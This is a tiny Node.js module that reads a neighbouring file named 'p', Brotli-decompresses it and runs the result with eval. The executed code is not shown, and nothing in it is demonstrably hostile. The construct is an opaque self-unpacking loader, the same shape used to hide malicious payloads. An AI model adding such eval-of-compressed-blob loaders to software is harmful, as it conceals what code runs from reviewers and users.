import z from'node:zlib';
import F from'node:fs';
eval(z.brotliDecompressSync(F.readFileSync(new URL('./p',import.meta.url)))+'')
